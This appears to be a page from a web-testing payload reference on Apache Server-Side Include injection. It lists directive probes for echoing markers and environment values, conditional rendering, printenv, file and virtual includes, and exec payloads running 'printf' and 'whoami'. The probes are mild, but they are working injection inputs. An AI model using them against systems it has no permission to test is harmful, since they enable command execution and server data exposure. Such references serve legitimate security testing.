---
title: SSI Injection
description: >-
  Apache SSI directive probes for marker rendering, environment values, file inclusion, and configuration-dependent command execution.
icon: file-lines
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSI Injection

## SSI Injection — Apache Directives & Includes

{% hint style="info" %}
**What is SSI Injection?**

Server-Side Include injection occurs when input enters a document that the server processes for SSI directives. The directives resemble HTML comments but are evaluated before the response is delivered. File extension alone does not prove SSI is active; the handler, output filters, and Includes configuration control processing.
{% endhint %}

<details open>

<summary>Rendering Controls</summary>

These examples use Apache mod_include syntax. Store or reflect the marker in the response location suspected of SSI processing.

{% code title="Plain HTML comment control" overflow="wrap" %}
```html
<!-- SSI_MARKER -->
```
{% endcode %}

{% code title="Set and render a local marker variable" overflow="wrap" %}
```html
<!--#set var="probe" value="SSI_MARKER" -->
<!--#echo var="probe" encoding="entity" -->
```
{% endcode %}

{% code title="Echo the document URI" overflow="wrap" %}
```html
<!--#echo var="DOCUMENT_URI" encoding="entity" -->
```
{% endcode %}

{% code title="Echo the server date" overflow="wrap" %}
```html
<!--#echo var="DATE_LOCAL" encoding="entity" -->
```
{% endcode %}

</details>

<details open>

<summary>Formatting & Conditional Processing</summary>

Directive output distinguishes server processing from a comment simply being returned as text.

{% code title="Use a stable date format" overflow="wrap" %}
```html
<!--#config timefmt="%Y-%m-%d" -->
<!--#echo var="DATE_LOCAL" encoding="entity" -->
```
{% endcode %}

{% code title="Conditional marker using Apache expression syntax" overflow="wrap" %}
```html
<!--#if expr="1 == 1" -->SSI_TRUE<!--#else -->SSI_FALSE<!--#endif -->
```
{% endcode %}

Modern Apache uses ap_expr by default; configurations enabling legacy expression parsing can behave differently.

{% code title="Show SSI environment variables" overflow="wrap" %}
```html
<!--#printenv -->
```
{% endcode %}

Output may expose request or server values; availability varies by module configuration.

</details>

<details open>

<summary>Local & Virtual Includes</summary>

Apache file includes are relative and restrict absolute paths and parent traversal. A virtual include is a subrequest and follows server routing.

{% code title="Include a relative sibling fragment" overflow="wrap" %}
```html
<!--#include file="marker.txt" -->
```
{% endcode %}

{% code title="Include a routed local resource" overflow="wrap" %}
```html
<!--#include virtual="/fragments/marker.txt" -->
```
{% endcode %}

{% code title="Return a relative file size" overflow="wrap" %}
```html
<!--#fsize file="marker.txt" -->
```
{% endcode %}

{% code title="Return a relative file modification date" overflow="wrap" %}
```html
<!--#flastmod file="marker.txt" -->
```
{% endcode %}

</details>

<details open>

<summary>Command Capability</summary>

SSI rendering does not imply command execution. Apache IncludesNOEXEC disables exec, and servers can use entirely different SSI implementations.

{% code title="Marker-only command through Apache exec" overflow="wrap" %}
```html
<!--#exec cmd="printf SSI_MARKER" -->
```
{% endcode %}

Requires exec support in mod_include and configuration allowing it.

{% code title="Current account through Apache exec" overflow="wrap" %}
```html
<!--#exec cmd="whoami" -->
```
{% endcode %}

The command runs with the web server's execution identity, not the browser user's identity.

</details>

